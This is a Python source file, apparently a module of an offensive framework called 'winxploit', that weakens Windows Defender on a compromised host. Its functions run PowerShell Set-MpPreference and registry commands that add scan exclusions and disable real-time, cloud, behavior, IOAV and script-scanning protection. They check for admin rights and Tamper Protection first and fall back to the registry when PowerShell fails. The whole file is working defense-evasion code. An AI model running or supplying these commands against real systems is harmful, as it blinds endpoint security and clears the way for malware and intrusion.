"""
winxploit.modules.evasion.defender - Windows Defender Evasion Module
=====================================================================

Disables or configures Windows Defender features to prevent detection
of post-exploitation activity.  All techniques require administrative
privileges and may be blocked by Tamper Protection.

Actions implemented:

1. **Add Exclusion** -- Adds path or process exclusions via
   ``Set-MpPreference -ExclusionPath`` / ``-ExclusionProcess`` so that
   Defender skips scanning specified locations or processes.

2. **Disable Real-Time Protection** -- Sets
   ``Set-MpPreference -DisableRealtimeMonitoring $true`` to stop
   on-access file scanning.

3. **Disable Cloud-Delivered Protection** -- Disables cloud lookups
   (MAPS) and sample submission to prevent cloud-based detections.

4. **Disable Behavior Monitoring** -- Disables real-time behavior
   analysis that detects suspicious process activity patterns.

5. **Disable All** -- Applies all above techniques for maximum
   coverage, including IOAV protection and script scanning.

MITRE ATT&CK: T1562.001 (Impair Defenses: Disable or Modify Tools)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import re
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

_DEFENDER_PREFS_KEY = (
    r"HKLM\SOFTWARE\Policies\Microsoft\Windows Defender"
)
_DEFENDER_RT_KEY = (
    r"HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection"
)


class DefenderEvasionModule(BaseModule):
    """Disable or weaken Windows Defender to evade detection.

    Provides multiple actions for manipulating Defender settings
    including adding exclusions, disabling real-time protection,
    cloud-delivered protection, and behavior monitoring.

    All actions require administrative privileges and may be
    blocked by Tamper Protection (Windows 10 1903+).
    """

    # -- Module metadata ----------------------------------------------------

    name = "evasion/defender"
    description = (
        "Disable or weaken Windows Defender real-time protection, "
        "cloud protection, behavior monitoring, and add exclusions"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1562/001/",
        "https://learn.microsoft.com/en-us/powershell/module/defender/set-mppreference",
        "https://www.ired.team/offensive-security/defense-evasion/disabling-windows-defender",
    ]
    mitre_attack = ["T1562.001"]
    target_os = ["Windows 10", "Windows 11", "Windows Server 2016",
                 "Windows Server 2019", "Windows Server 2022"]
    required_privileges = ["Administrator"]
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.HIGH
    opsec_artifacts = [
        "Windows Defender event log entries (1116, 5001, 5007, 5010, 5012)",
        "Registry modifications under HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender",
        "PowerShell ScriptBlock logging captures Set-MpPreference calls",
        "Tamper Protection alert if enabled (event 1009)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = True

    # -- Instance state -----------------------------------------------------

    _actions_taken: list[dict[str, Any]]
    _original_settings: dict[str, Any]

    def __init__(self) -> None:
        self._actions_taken = []
        self._original_settings = {}
        super().__init__()

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session to use for execution",
            option_type=OptionType.INTEGER,
            required=True,
            default=1,
        )
        self.register_option(
            name="ACTION",
            description="Defender evasion action to perform",
            option_type=OptionType.ENUM,
            required=True,
            default="add_exclusion",
            choices=[
                "add_exclusion",
                "disable_realtime",
                "disable_cloud",
                "disable_behavior",
                "disable_all",
            ],
        )
        self.register_option(
            name="EXCLUSION_PATH",
            description="Path to add as Defender exclusion (for add_exclusion action)",
            option_type=OptionType.STRING,
            required=False,
            default=r"C:\Windows\Temp",
        )
        self.register_option(
            name="EXCLUSION_PROCESS",
            description="Process name to add as Defender exclusion (for add_exclusion action)",
            option_type=OptionType.STRING,
            required=False,
            default=None,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Check if Defender is running and can be manipulated."""
        try:
            # Check if running as admin
            stdout, _, rc = await self._exec(session, "whoami /priv")
            if rc != 0:
                return CheckResult.not_vulnerable(
                    details="Cannot enumerate privileges.",
                )

            is_admin = "SeShutdownPrivilege" in (stdout or "")
            if not is_admin:
                # Check group membership
                stdout2, _, rc2 = await self._exec(session, "whoami /groups")
                is_admin = "S-1-5-32-544" in (stdout2 or "")

            if not is_admin:
                return CheckResult.not_vulnerable(
                    details="Administrative privileges required for Defender manipulation.",
                )

            # Check if Defender is running
            svc_stdout, _, svc_rc = await self._exec(
                session, "sc query WinDefend 2>nul"
            )
            defender_running = svc_rc == 0 and "RUNNING" in (svc_stdout or "").upper()

            if not defender_running:
                return CheckResult.not_vulnerable(
                    details="Windows Defender service (WinDefend) is not running.",
                )

            # Check Tamper Protection status
            tamper_stdout, _, tamper_rc = await self._exec(
                session,
                'reg query "HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\Features" '
                '/v TamperProtection 2>nul',
            )
            tamper_enabled = False
            if tamper_rc == 0 and tamper_stdout:
                match = re.search(
                    r"TamperProtection\s+REG_DWORD\s+0x([0-9a-fA-F]+)",
                    tamper_stdout,
                )
                if match and int(match.group(1), 16) == 5:
                    tamper_enabled = True

            if tamper_enabled:
                return CheckResult.likely_vulnerable(
                    confidence=0.4,
                    details=(
                        "Defender is running with Tamper Protection ENABLED. "
                        "Set-MpPreference commands may be blocked. "
                        "Registry-based approach may also fail."
                    ),
                )

            return CheckResult.likely_vulnerable(
                confidence=0.9,
                details=(
                    "Defender is running, admin privileges confirmed, "
                    "Tamper Protection appears disabled. "
                    "Evasion techniques should succeed."
                ),
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(
                details=f"Defender check failed: {exc}",
            )

    async def run(self, session: Any) -> ModuleResult:
        """Execute the selected Defender evasion action."""
        start_time = datetime.now(UTC)
        action = self.get_option("ACTION")
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        output_lines.append("=" * 70)
        output_lines.append("  WINDOWS DEFENDER EVASION")
        output_lines.append("=" * 70)
        output_lines.append("")

        # Save current settings for cleanup
        output_lines.append("[*] Capturing current Defender settings ...")
        await self._save_current_settings(session)
        output_lines.append("[+] Settings captured")
        output_lines.append("")

        try:
            if action == "add_exclusion":
                success = await self._add_exclusion(session, output_lines, artifacts)
            elif action == "disable_realtime":
                success = await self._disable_realtime(session, output_lines, artifacts)
            elif action == "disable_cloud":
                success = await self._disable_cloud(session, output_lines, artifacts)
            elif action == "disable_behavior":
                success = await self._disable_behavior(session, output_lines, artifacts)
            elif action == "disable_all":
                success = await self._disable_all(session, output_lines, artifacts)
            else:
                return ModuleResult.failure(
                    error=f"Unknown action: {action}",
                    output="\n".join(output_lines),
                )

            if not success:
                output_lines.append("")
                output_lines.append(
                    "[!] Action failed -- Tamper Protection may be blocking changes"
                )
                return ModuleResult.failure(
                    error="Defender evasion failed -- check Tamper Protection status",
                    output="\n".join(output_lines),
                )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"Defender evasion failed: {exc}",
                output="\n".join(output_lines),
            )

        # Verify changes
        output_lines.append("")
        output_lines.append("[*] Verifying Defender configuration changes ...")
        verified = await self._verify_changes(session, action)
        if verified:
            output_lines.append("[+] Changes verified successfully")
        else:
            output_lines.append("[!] Could not verify changes (may still be effective)")

        output_lines.append("")
        output_lines.append("=" * 70)
        output_lines.append("  DEFENDER EVASION COMPLETE")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "action": action,
                "actions_taken": self._actions_taken,
                "original_settings": self._original_settings,
                "verified": verified,
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1562.001"],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Re-enable Defender features that were disabled."""
        success = True

        for action_record in self._actions_taken:
            action_type = action_record.get("type", "")
            cleanup_cmd = action_record.get("cleanup_cmd", "")

            if cleanup_cmd:
                _, stderr, rc = await self._exec(session, cleanup_cmd)
                if rc != 0:
                    success = False
                else:
                    # Verify the cleanup actually took effect for key actions
                    if action_type == "disable_realtime" or action_type == "disable_realtime_reg":
                        verify_cmd = (
                            'powershell.exe -NoProfile -NonInteractive -Command "'
                            "(Get-MpPreference -ErrorAction SilentlyContinue)."
                            'DisableRealtimeMonitoring"'
                        )
                        stdout, _, _ = await self._exec(session, verify_cmd)
                        if "True" in (stdout or ""):
                            success = False  # Cleanup did not take effect

        return success

    # ======================================================================
    # Action Implementations
    # ======================================================================

    async def _add_exclusion(
        self,
        session: Any,
        output_lines: list[str],
        artifacts: list[Artifact],
    ) -> bool:
        """Add path and/or process exclusions to Defender."""
        output_lines.append("[*] Action: Add Defender Exclusions")
        any_success = False

        # Sanitize user inputs for exclusion path/process
        excl_path = self.get_option("EXCLUSION_PATH")
        excl_process = self.get_option("EXCLUSION_PROCESS")

        if excl_path:
            try:
                sanitize_command_arg(excl_path)
            except ValueError as exc:
                output_lines.append(f"[-] Invalid EXCLUSION_PATH: {exc}")
                excl_path = None

        if excl_process:
            try:
                sanitize_command_arg(excl_process)
            except ValueError as exc:
                output_lines.append(f"[-] Invalid EXCLUSION_PROCESS: {exc}")
                excl_process = None

        # Add path exclusion
        if excl_path:
            output_lines.append(f"[*] Adding path exclusion: {excl_path}")
            cmd = (
                f'powershell.exe -NoProfile -NonInteractive -Command "'
                f"Set-MpPreference -ExclusionPath '{excl_path}' -ErrorAction Stop; "
                f"Write-Output 'EXCLUSION_PATH_SUCCESS'"
                f'"'
            )
            stdout, stderr, rc = await self._exec(session, cmd)

            if "EXCLUSION_PATH_SUCCESS" in (stdout or ""):
                output_lines.append(f"[+] Path exclusion added: {excl_path}")
                any_success = True
                self._actions_taken.append({
                    "type": "exclusion_path",
                    "value": excl_path,
                    "cleanup_cmd": (
                        f'powershell.exe -NoProfile -NonInteractive -Command "'
                        f"Remove-MpPreference -ExclusionPath '{excl_path}'"
                        f'"'
                    ),
                })
                artifacts.append(Artifact(
                    artifact_type=ArtifactType.REGISTRY,
                    path=f"Defender Exclusion Path: {excl_path}",
                    action=ArtifactAction.CREATED,
                    cleanup_command=(
                        f"Remove-MpPreference -ExclusionPath '{excl_path}'"
                    ),
                    description=f"Defender path exclusion for {excl_path}",
                ))
            else:
                output_lines.append(
                    f"[-] Failed to add path exclusion: {(stderr or '').strip()}"
                )

                # Fallback: registry-based exclusion
                output_lines.append("[*] Trying registry-based exclusion ...")
                reg_cmd = (
                    f'reg add "{_DEFENDER_PREFS_KEY}\\Exclusions\\Paths" '
                    f'/v "{excl_path}" /t REG_DWORD /d 0 /f'
                )
                _, stderr2, rc2 = await self._exec(session, reg_cmd)
                if rc2 == 0:
                    output_lines.append(f"[+] Path exclusion added via registry: {excl_path}")
                    any_success = True
                    self._actions_taken.append({
                        "type": "exclusion_path_reg",
                        "value": excl_path,
                        "cleanup_cmd": (
                            f'reg delete "{_DEFENDER_PREFS_KEY}\\Exclusions\\Paths" '
                            f'/v "{excl_path}" /f'
                        ),
                    })
                    artifacts.append(Artifact(
                        artifact_type=ArtifactType.REGISTRY,
                        path=f"{_DEFENDER_PREFS_KEY}\\Exclusions\\Paths\\{excl_path}",
                        action=ArtifactAction.CREATED,
                        description=f"Defender path exclusion (registry) for {excl_path}",
                    ))
                else:
                    output_lines.append(
                        f"[-] Registry fallback also failed: {(stderr2 or '').strip()}"
                    )

        # Add process exclusion
        if excl_process:
            output_lines.append(f"[*] Adding process exclusion: {excl_process}")
            cmd = (
                f'powershell.exe -NoProfile -NonInteractive -Command "'
                f"Set-MpPreference -ExclusionProcess '{excl_process}' -ErrorAction Stop; "
                f"Write-Output 'EXCLUSION_PROCESS_SUCCESS'"
                f'"'
            )
            stdout, stderr, rc = await self._exec(session, cmd)

            if "EXCLUSION_PROCESS_SUCCESS" in (stdout or ""):
                output_lines.append(f"[+] Process exclusion added: {excl_process}")
                any_success = True
                self._actions_taken.append({
                    "type": "exclusion_process",
                    "value": excl_process,
                    "cleanup_cmd": (
                        f'powershell.exe -NoProfile -NonInteractive -Command "'
                        f"Remove-MpPreference -ExclusionProcess '{excl_process}'"
                        f'"'
                    ),
                })
                artifacts.append(Artifact(
                    artifact_type=ArtifactType.REGISTRY,
                    path=f"Defender Exclusion Process: {excl_process}",
                    action=ArtifactAction.CREATED,
                    cleanup_command=(
                        f"Remove-MpPreference -ExclusionProcess '{excl_process}'"
                    ),
                    description=f"Defender process exclusion for {excl_process}",
                ))
            else:
                output_lines.append(
                    f"[-] Failed to add process exclusion: {(stderr or '').strip()}"
                )

        return any_success

    async def _disable_realtime(
        self,
        session: Any,
        output_lines: list[str],
        artifacts: list[Artifact],
    ) -> bool:
        """Disable Defender real-time protection."""
        output_lines.append("[*] Action: Disable Real-Time Protection")

        # Try PowerShell Set-MpPreference
        cmd = (
            'powershell.exe -NoProfile -NonInteractive -Command "'
            "Set-MpPreference -DisableRealtimeMonitoring $true -ErrorAction Stop; "
            "Write-Output 'REALTIME_DISABLE_SUCCESS'"
            '"'
        )
        stdout, stderr, rc = await self._exec(session, cmd)

        if "REALTIME_DISABLE_SUCCESS" in (stdout or ""):
            output_lines.append("[+] Real-time protection DISABLED via Set-MpPreference")
            self._actions_taken.append({
                "type": "disable_realtime",
                "cleanup_cmd": (
                    'powershell.exe -NoProfile -NonInteractive -Command "'
                    "Set-MpPreference -DisableRealtimeMonitoring $false"
                    '"'
                ),
            })
            artifacts.append(Artifact(
                artifact_type=ArtifactType.REGISTRY,
                path="Defender Real-Time Protection",
                action=ArtifactAction.MODIFIED,
                cleanup_command="Set-MpPreference -DisableRealtimeMonitoring $false",
                description="Windows Defender real-time protection disabled",
            ))
            return True

        # Fallback: registry-based disable
        output_lines.append("[-] Set-MpPreference failed, trying registry ...")
        reg_cmd = (
            f'reg add "{_DEFENDER_RT_KEY}" '
            '/v DisableRealtimeMonitoring /t REG_DWORD /d 1 /f'
        )
        _, stderr2, rc2 = await self._exec(session, reg_cmd)

        if rc2 == 0:
            output_lines.append("[+] Real-time protection DISABLED via registry")
            self._actions_taken.append({
                "type": "disable_realtime_reg",
                "cleanup_cmd": (
                    f'reg add "{_DEFENDER_RT_KEY}" '
                    '/v DisableRealtimeMonitoring /t REG_DWORD /d 0 /f'
                ),
            })
            artifacts.append(Artifact(
                artifact_type=ArtifactType.REGISTRY,
                path=f"{_DEFENDER_RT_KEY}\\DisableRealtimeMonitoring",
                action=ArtifactAction.MODIFIED,
                description="Defender real-time protection disabled via registry",
            ))
            return True

        output_lines.append(f"[-] Failed to disable real-time protection: {(stderr2 or stderr or '').strip()}")
        return False

    async def _disable_cloud(
        self,
        session: Any,
        output_lines: list[str],
        artifacts: list[Artifact],
    ) -> bool:
        """Disable cloud-delivered protection (MAPS) and sample submission."""
        output_lines.append("[*] Action: Disable Cloud-Delivered Protection")
        any_success = False

        # Disable MAPS
        cmd_maps = (
            'powershell.exe -NoProfile -NonInteractive -Command "'
            "Set-MpPreference -MAPSReporting Disabled -ErrorAction Stop; "
            "Write-Output 'MAPS_DISABLE_SUCCESS'"
            '"'
        )
        stdout, stderr, rc = await self._exec(session, cmd_maps)

        if "MAPS_DISABLE_SUCCESS" in (stdout or ""):
            output_lines.append("[+] MAPS (cloud-delivered protection) DISABLED")
            any_success = True
            self._actions_taken.append({
                "type": "disable_maps",
                "cleanup_cmd": (
                    'powershell.exe -NoProfile -NonInteractive -Command "'
                    "Set-MpPreference -MAPSReporting Advanced"
                    '"'
                ),
            })
            artifacts.append(Artifact(
                artifact_type=ArtifactType.REGISTRY,
                path="Defender MAPS Reporting",
                action=ArtifactAction.MODIFIED,
                description="Cloud-delivered protection (MAPS) disabled",
            ))
        else:
            output_lines.append(f"[-] MAPS disable failed: {(stderr or '').strip()}")

        # Disable sample submission
        cmd_submit = (
            'powershell.exe -NoProfile -NonInteractive -Command "'
            "Set-MpPreference -SubmitSamplesConsent NeverSend -ErrorAction Stop; "
            "Write-Output 'SUBMIT_DISABLE_SUCCESS'"
            '"'
        )
        stdout2, stderr2, rc2 = await self._exec(session, cmd_submit)

        if "SUBMIT_DISABLE_SUCCESS" in (stdout2 or ""):
            output_lines.append("[+] Sample submission DISABLED")
            any_success = True
            self._actions_taken.append({
                "type": "disable_submit",
                "cleanup_cmd": (
                    'powershell.exe -NoProfile -NonInteractive -Command "'
                    "Set-MpPreference -SubmitSamplesConsent SendSafeSamples"
                    '"'
                ),
            })
        else:
            output_lines.append(f"[-] Sample submission disable failed: {(stderr2 or '').strip()}")

        return any_success

    async def _disable_behavior(
        self,
        session: Any,
        output_lines: list[str],
        artifacts: list[Artifact],
    ) -> bool:
        """Disable behavior monitoring."""
        output_lines.append("[*] Action: Disable Behavior Monitoring")

        cmd = (
            'powershell.exe -NoProfile -NonInteractive -Command "'
            "Set-MpPreference -DisableBehaviorMonitoring $true -ErrorAction Stop; "
            "Write-Output 'BEHAVIOR_DISABLE_SUCCESS'"
            '"'
        )
        stdout, stderr, rc = await self._exec(session, cmd)

        if "BEHAVIOR_DISABLE_SUCCESS" in (stdout or ""):
            output_lines.append("[+] Behavior monitoring DISABLED")
            self._actions_taken.append({
                "type": "disable_behavior",
                "cleanup_cmd": (
                    'powershell.exe -NoProfile -NonInteractive -Command "'
                    "Set-MpPreference -DisableBehaviorMonitoring $false"
                    '"'
                ),
            })
            artifacts.append(Artifact(
                artifact_type=ArtifactType.REGISTRY,
                path="Defender Behavior Monitoring",
                action=ArtifactAction.MODIFIED,
                description="Defender behavior monitoring disabled",
            ))
            return True

        # Registry fallback
        output_lines.append("[-] Set-MpPreference failed, trying registry ...")
        reg_cmd = (
            f'reg add "{_DEFENDER_RT_KEY}" '
            '/v DisableBehaviorMonitoring /t REG_DWORD /d 1 /f'
        )
        _, stderr2, rc2 = await self._exec(session, reg_cmd)

        if rc2 == 0:
            output_lines.append("[+] Behavior monitoring DISABLED via registry")
            self._actions_taken.append({
                "type": "disable_behavior_reg",
                "cleanup_cmd": (
                    f'reg add "{_DEFENDER_RT_KEY}" '
                    '/v DisableBehaviorMonitoring /t REG_DWORD /d 0 /f'
                ),
            })
            return True

        output_lines.append(f"[-] Failed to disable behavior monitoring: {(stderr2 or stderr or '').strip()}")
        return False

    async def _disable_all(
        self,
        session: Any,
        output_lines: list[str],
        artifacts: list[Artifact],
    ) -> bool:
        """Disable all Defender protections for maximum evasion."""
        output_lines.append("[*] Action: Disable All Defender Protections")
        output_lines.append("")
        any_success = False

        # 1. Add exclusions
        output_lines.append("[*] Step 1: Adding exclusions ...")
        if await self._add_exclusion(session, output_lines, artifacts):
            any_success = True
        output_lines.append("")

        # 2. Disable real-time protection
        output_lines.append("[*] Step 2: Disabling real-time protection ...")
        if await self._disable_realtime(session, output_lines, artifacts):
            any_success = True
        output_lines.append("")

        # 3. Disable cloud protection
        output_lines.append("[*] Step 3: Disabling cloud-delivered protection ...")
        if await self._disable_cloud(session, output_lines, artifacts):
            any_success = True
        output_lines.append("")

        # 4. Disable behavior monitoring
        output_lines.append("[*] Step 4: Disabling behavior monitoring ...")
        if await self._disable_behavior(session, output_lines, artifacts):
            any_success = True
        output_lines.append("")

        # 5. Disable IOAV protection (IE/Office downloads scanning)
        output_lines.append("[*] Step 5: Disabling IOAV protection ...")
        if await self._disable_ioav(session, output_lines, artifacts):
            any_success = True
        output_lines.append("")

        # 6. Disable script scanning
        output_lines.append("[*] Step 6: Disabling script scanning ...")
        if await self._disable_script_scanning(session, output_lines, artifacts):
            any_success = True

        return any_success

    async def _disable_ioav(
        self,
        session: Any,
        output_lines: list[str],
        artifacts: list[Artifact],
    ) -> bool:
        """Disable IOAV (Internet/Office downloaded files) protection."""
        cmd = (
            'powershell.exe -NoProfile -NonInteractive -Command "'
            "Set-MpPreference -DisableIOAVProtection $true -ErrorAction Stop; "
            "Write-Output 'IOAV_DISABLE_SUCCESS'"
            '"'
        )
        stdout, stderr, rc = await self._exec(session, cmd)

        if "IOAV_DISABLE_SUCCESS" in (stdout or ""):
            output_lines.append("[+] IOAV protection DISABLED")
            self._actions_taken.append({
                "type": "disable_ioav",
                "cleanup_cmd": (
                    'powershell.exe -NoProfile -NonInteractive -Command "'
                    "Set-MpPreference -DisableIOAVProtection $false"
                    '"'
                ),
            })
            artifacts.append(Artifact(
                artifact_type=ArtifactType.REGISTRY,
                path="Defender IOAV Protection",
                action=ArtifactAction.MODIFIED,
                description="Defender IOAV protection disabled",
            ))
            return True

        output_lines.append(f"[-] IOAV disable failed: {(stderr or '').strip()}")
        return False

    async def _disable_script_scanning(
        self,
        session: Any,
        output_lines: list[str],
        artifacts: list[Artifact],
    ) -> bool:
        """Disable script scanning via registry."""
        reg_cmd = (
            f'reg add "{_DEFENDER_RT_KEY}" '
            '/v DisableScriptScanning /t REG_DWORD /d 1 /f'
        )
        _, stderr, rc = await self._exec(session, reg_cmd)

        if rc == 0:
            output_lines.append("[+] Script scanning DISABLED via registry")
            self._actions_taken.append({
                "type": "disable_script_scanning",
                "cleanup_cmd": (
                    f'reg delete "{_DEFENDER_RT_KEY}" '
                    '/v DisableScriptScanning /f'
                ),
            })
            artifacts.append(Artifact(
                artifact_type=ArtifactType.REGISTRY,
                path=f"{_DEFENDER_RT_KEY}\\DisableScriptScanning",
                action=ArtifactAction.CREATED,
                description="Defender script scanning disabled via registry",
            ))
            return True

        output_lines.append(f"[-] Script scanning disable failed: {(stderr or '').strip()}")
        return False

    # ======================================================================
    # Settings capture and verification
    # ======================================================================

    async def _save_current_settings(self, session: Any) -> None:
        """Capture current Defender settings for cleanup/rollback."""
        cmd = (
            'powershell.exe -NoProfile -NonInteractive -Command "'
            "try { $p = Get-MpPreference -ErrorAction Stop; "
            "Write-Output ('RT:' + $p.DisableRealtimeMonitoring); "
            "Write-Output ('BM:' + $p.DisableBehaviorMonitoring); "
            "Write-Output ('IOAV:' + $p.DisableIOAVProtection); "
            "Write-Output ('MAPS:' + $p.MAPSReporting); "
            "Write-Output ('SUBMIT:' + $p.SubmitSamplesConsent) "
            "} catch { Write-Output 'SETTINGS_ERROR' }\""
        )
        stdout, _, rc = await self._exec(session, cmd)

        if rc == 0 and stdout:
            for line in stdout.splitlines():
                line = line.strip()
                if ":" in line:
                    key, val = line.split(":", 1)
                    self._original_settings[key.strip()] = val.strip()

    async def _verify_changes(self, session: Any, action: str) -> bool:
        """Verify that the Defender configuration was changed."""
        if action == "add_exclusion":
            excl_path = self.get_option("EXCLUSION_PATH")
            if excl_path:
                cmd = (
                    f'powershell.exe -NoProfile -NonInteractive -Command "'
                    f"(Get-MpPreference).ExclusionPath -contains '{excl_path}'"
                    f'"'
                )
                stdout, _, rc = await self._exec(session, cmd)
                return "True" in (stdout or "")

        elif action == "disable_realtime":
            cmd = (
                'powershell.exe -NoProfile -NonInteractive -Command "'
                "(Get-MpPreference).DisableRealtimeMonitoring"
                '"'
            )
            stdout, _, rc = await self._exec(session, cmd)
            return "True" in (stdout or "")

        elif action == "disable_cloud":
            cmd = (
                'powershell.exe -NoProfile -NonInteractive -Command "'
                "(Get-MpPreference).MAPSReporting"
                '"'
            )
            stdout, _, rc = await self._exec(session, cmd)
            return "0" in (stdout or "").strip()

        elif action == "disable_behavior":
            cmd = (
                'powershell.exe -NoProfile -NonInteractive -Command "'
                "(Get-MpPreference).DisableBehaviorMonitoring"
                '"'
            )
            stdout, _, rc = await self._exec(session, cmd)
            return "True" in (stdout or "")

        elif action == "disable_all":
            # Just check real-time as a canary
            cmd = (
                'powershell.exe -NoProfile -NonInteractive -Command "'
                "(Get-MpPreference).DisableRealtimeMonitoring"
                '"'
            )
            stdout, _, rc = await self._exec(session, cmd)
            return "True" in (stdout or "")

        return False

    # ======================================================================
    # Helpers
    # ======================================================================

    async def _exec(
        self, session: Any, command: str
    ) -> tuple[str, str, int]:
        """Execute a command and return (stdout, stderr, return_code)."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)
